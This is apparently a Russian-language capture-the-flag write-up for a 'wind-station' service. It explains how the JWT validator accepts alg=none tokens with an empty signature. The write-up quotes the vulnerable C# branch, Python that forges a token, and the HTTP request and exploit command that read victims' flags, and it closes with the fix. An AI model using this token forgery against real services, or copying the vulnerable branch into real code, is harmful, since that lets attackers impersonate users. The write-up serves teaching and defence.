# Уязвимость №1 — JWT: валидатор принимает подписи `alg=none`

Весь v4 ходит в api по JWT (HS256, claims `{sub,id,iat,exp}`), и проверяется
подпись ровно в одном месте — `Jwt.Validate` в
`services/wind-station/v4/api/Jwt.cs`. Валидатор читает `alg` из заголовка и
содержит ветку, которая при `alg: none` и пустой сигнатурной части вообще
пропускает HMAC-проверку (срок действия при этом всё ещё проверяется):

```csharp
if (alg.Equals("none", StringComparison.OrdinalIgnoreCase) && parts[2].Length == 0)
{
    return ParseClaims(payloadBytes);
}
```

Дальше идёт корректная ветка HS256 с `FixedTimeEquals`, но до неё дело не
доходит: достаточно собрать трёхчастный токен, у которого третья часть —
пустая строка. Зная имя пользователя, любой может выдать себя за него.

Важное ограничение: ролей в токене нет. `CurrentUser`
(`services/wind-station/v4/api/App.cs`) по `sub` перечитывает строку из
postgres — `is_admin` берётся оттуда, а не из токена:

```csharp
"SELECT id, username, pass_hash, salt, context, is_admin, created, balance FROM users WHERE username = $1"
```

Поэтому поддельный токен даёт ровно идентификатор жертвы и не открывает
админские ручки (`/api/admin/*` по-прежнему отдают 403).

Флаг лежит в `users.context` — приватном поле профиля, которое чекер сажает
легитимным `POST /api/context` после регистрации жертвы.

## Эксплуатация

1. Из публичного `flag_id` берётся список пользователей:
   `{"users": ["u_xxx", ...]}`.

2. Для каждого имени собирается поддельный токен (Python из сплойта):

   ```python
   header  = b64url(b'{"alg":"none","typ":"JWT"}')   # eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0
   payload = b64url(json.dumps({"sub": username, "id": 1,
                                "iat": now, "exp": now + 3600}).encode())
   token = header + "." + payload + "."              # пустая сигнатура, точка в конце
   ```

   `exp` должен быть в будущем — просроченный токен отклоняется и на
   уязвимой сборке.

3. С этим Bearer-токеном вызывается обычный приватный эндпоинт:

   ```
   GET /api/context HTTP/1.1
   Host: <host>:8080
   Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.<payload>.
   ```

4. В ответе в поле `context` возвращается `<флаг>` жертвы. Игра портов не
   меняет — всё идёт на игровой 8080 через `web`-прокси.

## Защита

Удалить ветку `none` из `Validate` — оставить только HS256 (строка
`if (!string.Equals(alg, "HS256", ...)) return null;` в коде уже есть,
исправление — просто выкинуть предыдущие четыре строки):

```csharp
if (!string.Equals(alg, "HS256", StringComparison.Ordinal))
{
    return null;
}
```

Ещё надёжнее — отдать проверку подписи штатному валидатору ASP.NET Core.
Получение ролей из базы при этом менять не нужно.

## Эксплойт

`sploits/wind-station/v4/exploit_v1.py` — stdlib-only, читает флаги через
`GET /api/context` с поддельным токеном:

```sh
python3 sploits/wind-station/v4/exploit_v1.py <host> '{"users":["u_xxx"]}'
```
